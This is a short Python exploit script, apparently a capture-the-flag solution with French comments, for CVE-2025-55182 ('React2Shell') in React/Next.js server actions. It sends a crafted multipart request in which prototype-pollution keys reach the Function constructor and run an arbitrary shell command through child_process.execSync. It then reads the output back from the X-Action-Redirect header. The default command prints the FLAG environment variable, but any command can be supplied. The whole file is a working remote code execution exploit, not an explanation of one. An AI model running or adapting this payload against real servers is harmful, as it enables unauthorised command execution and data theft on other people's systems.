#!/usr/bin/env python3
"""React2Shell (CVE-2025-55182) : exécute une commande sur le panel et affiche sa sortie.

Usage : python3 solve.py http://<instance>:3000 ["commande"]
Sans commande : lit la variable d'environnement FLAG.
Bibliothèque standard uniquement.
"""
import json
import sys
import urllib.error
import urllib.parse
import urllib.request

url = sys.argv[1].rstrip("/") + "/"
cmd = sys.argv[2] if len(sys.argv) > 2 else "printenv FLAG"

js = (
    "var o=process.mainModule.require('child_process').execSync("
    + json.dumps(cmd)
    + ").toString();"
    "throw Object.assign(new Error('NEXT_REDIRECT'),"
    "{digest:'NEXT_REDIRECT;push;/x?o='+encodeURIComponent(o)+';307;'});"
)

chunk0 = {
    "then": "$1:__proto__:then",
    "status": "resolved_model",
    "reason": -1,
    "value": '{"then":"$B1337"}',
    "_response": {
        "_prefix": js,
        "_chunks": "$Q2",
        "_formData": {"get": "$1:constructor:constructor"},
    },
}
parts = {"0": json.dumps(chunk0), "1": '"$@0"', "2": "[]"}

boundary = "----stayhydrated"
body = "".join(
    f'--{boundary}\r\nContent-Disposition: form-data; name="{k}"\r\n\r\n{v}\r\n'
    for k, v in parts.items()
) + f"--{boundary}--\r\n"

req = urllib.request.Request(
    url,
    data=body.encode(),
    method="POST",
    headers={
        "Next-Action": "x",
        "Content-Type": f"multipart/form-data; boundary={boundary}",
    },
)


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args):
        return None


try:
    resp = urllib.request.build_opener(NoRedirect).open(req)
except urllib.error.HTTPError as err:
    resp = err

location = resp.headers.get("X-Action-Redirect", "")
if "?o=" not in location:
    sys.exit(f"échec : HTTP {resp.status}, X-Action-Redirect={location!r}")
out = location.split("?o=", 1)[1].rsplit(";", 1)[0]
print(urllib.parse.unquote(out), end="")
